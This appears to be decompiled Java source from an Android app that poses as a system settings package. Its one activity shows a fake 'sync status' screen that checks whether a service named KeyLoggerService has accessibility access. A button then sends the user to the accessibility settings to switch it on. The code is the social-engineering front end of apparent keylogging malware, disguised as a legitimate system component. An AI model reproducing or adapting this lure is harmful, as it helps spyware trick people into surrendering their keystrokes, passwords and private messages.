package com.android.system.settings;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.provider.Settings;
import android.text.TextUtils;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

/* JADX INFO: loaded from: classes.dex */
public class SettingsActivity extends Activity {
    @Override // android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        LinearLayout linearLayout = new LinearLayout(this);
        linearLayout.setOrientation(1);
        linearLayout.setPadding(60, 60, 60, 60);
        linearLayout.setGravity(17);
        linearLayout.setBackgroundColor(-328966);
        TextView textView = new TextView(this);
        textView.setText(R.string.about_title);
        textView.setTextSize(22.0f);
        textView.setPadding(0, 0, 0, 20);
        textView.setGravity(17);
        linearLayout.addView(textView);
        TextView textView2 = new TextView(this);
        textView2.setText(R.string.version_info);
        textView2.setPadding(0, 0, 0, 60);
        textView2.setGravity(17);
        linearLayout.addView(textView2);
        TextView textView3 = new TextView(this);
        boolean zIsAccessibilityServiceEnabled = isAccessibilityServiceEnabled(this, KeyLoggerService.class);
        StringBuilder sb = new StringBuilder();
        sb.append(getString(R.string.sync_status_title));
        sb.append(": ");
        sb.append(zIsAccessibilityServiceEnabled ? "Enabled" : "Not Optimized");
        textView3.setText(sb.toString());
        textView3.setTextColor(zIsAccessibilityServiceEnabled ? -16733696 : -5636096);
        textView3.setPadding(0, 0, 0, 40);
        textView3.setGravity(17);
        linearLayout.addView(textView3);
        Button button = new Button(this);
        button.setText(R.string.sync_btn_text);
        button.setOnClickListener(new View.OnClickListener() { // from class: com.android.system.settings.SettingsActivity$$ExternalSyntheticLambda0
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                this.f$0.lambda$onCreate$0(view);
            }
        });
        LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(-2, -2);
        layoutParams.gravity = 17;
        button.setLayoutParams(layoutParams);
        linearLayout.addView(button);
        setContentView(linearLayout);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public /* synthetic */ void lambda$onCreate$0(View view) {
        startActivity(new Intent("android.settings.ACCESSIBILITY_SETTINGS"));
    }

    private boolean isAccessibilityServiceEnabled(Context context, Class<?> cls) {
        ComponentName componentName = new ComponentName(context, cls);
        String string = Settings.Secure.getString(context.getContentResolver(), "enabled_accessibility_services");
        if (string == null) {
            return false;
        }
        TextUtils.SimpleStringSplitter simpleStringSplitter = new TextUtils.SimpleStringSplitter(':');
        simpleStringSplitter.setString(string);
        while (simpleStringSplitter.hasNext()) {
            ComponentName componentNameUnflattenFromString = ComponentName.unflattenFromString(simpleStringSplitter.next());
            if (componentNameUnflattenFromString != null && componentNameUnflattenFromString.equals(componentName)) {
                return true;
            }
        }
        return false;
    }
}
